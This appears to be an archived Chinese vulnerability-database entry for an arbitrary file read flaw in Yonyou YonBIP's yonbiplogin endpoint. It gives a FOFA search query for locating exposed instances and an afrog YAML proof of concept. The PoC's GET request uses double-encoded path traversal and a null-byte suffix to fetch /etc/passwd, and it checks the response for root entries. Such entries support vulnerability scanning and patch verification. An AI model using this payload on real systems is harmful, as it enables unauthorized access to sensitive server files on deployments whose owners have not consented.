---
title: 'yonyou-yonbip-yonbiplogin-fileread: 用友YonBIP_yonbiplogin存在任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友YonBIP yonbiplogin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-yonbip-yonbiplogin-fileread.yaml
biupoc_url: https://poc.biu.life/ti/WWfqqeW6HbWvJH06jg4p_liUeJKUL_2n2jI2imR-hL10z20QZHiR2chIUxQUXwRx34XZ41TZ0rXqA4Oj2pqEWgUsCHkXKD_5WEnlrf6DaR27vWAeS4XN06rU_vc6SOdsndot8chxgA
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BYonBIP%E9%AB%98%E7%BA%A7%E7%89%88yonbiplogin%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3394914.html
- https://cn-sec.com/archives/3398966.html
- https://blog.csdn.net/IDHALASHAO/article/details/143888750
- https://ddpoc.com/DVB-2024-8440.html
- https://github.com/novysodope/fupo_for_yonyou
- https://wiki.shikangsi.com/post/share/7329f367-dd6e-48fb-b585-e10fbfc63bb2
---

# yonyou-yonbip-yonbiplogin-fileread: 用友YonBIP_yonbiplogin存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WWfqqeW6HbWvJH06jg4p_liUeJKUL_2n2jI2imR-hL10z20QZHiR2chIUxQUXwRx34XZ41TZ0rXqA4Oj2pqEWgUsCHkXKD_5WEnlrf6DaR27vWAeS4XN06rU_vc6SOdsndot8chxgA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友YonBIP yonbiplogin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

YonBIP用友商业创新平台，是用友在数字经济时代面向成长型、大型企业及巨型企业，融合了先进且高可用技术平台和公共与关键商业应用与服务，支撑和运行客户的商业创新（业务创新、管理变革），并且具有数字化、智能化、高弹性、安全可信、社会化、全球化、平台化、生态化等特征的综合型服务平台。用友YonBIP yonbiplogin存在任意文件读取漏洞，攻击者可通过该漏洞获取敏感信息。fofa: title="YonBIP" || title="数字化工作台"

## PoC

```yaml
id: yonyou-yonbip-yonbiplogin-fileread

info:
  name: 用友YonBIP_yonbiplogin存在任意文件读取漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    YonBIP用友商业创新平台，是用友在数字经济时代面向成长型、大型企业及巨型企业，融合了先进且高可用技术平台和公共与关键商业应用与服务，支撑和运行客户的商业创新（业务创新、管理变革），并且具有数字化、智能化、高弹性、安全可信、社会化、全球化、平台化、生态化等特征的综合型服务平台。用友YonBIP yonbiplogin存在任意文件读取漏洞，攻击者可通过该漏洞获取敏感信息。
    fofa: title="YonBIP" || title="数字化工作台"
  tags: yonyou,fileread
  created: 2024/11/29

rules:
  r0:
    request:
      method: GET
      path: /iuap-apcom-workbench/ucf-wh/yonbiplogin/..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd%2500.png.js
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-yonbip-yonbiplogin-fileread-用友yonbip-yonbiplogin存在任意文件读取漏洞.yaml`](../../pocs/2025/2025_yonyou-yonbip-yonbiplogin-fileread-用友yonbip-yonbiplogin存在任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-yonbip-yonbiplogin-fileread.yaml
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BYonBIP%E9%AB%98%E7%BA%A7%E7%89%88yonbiplogin%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3394914.html
- https://cn-sec.com/archives/3398966.html
- https://blog.csdn.net/IDHALASHAO/article/details/143888750
- https://ddpoc.com/DVB-2024-8440.html
- https://github.com/novysodope/fupo_for_yonyou
- https://wiki.shikangsi.com/post/share/7329f367-dd6e-48fb-b585-e10fbfc63bb2
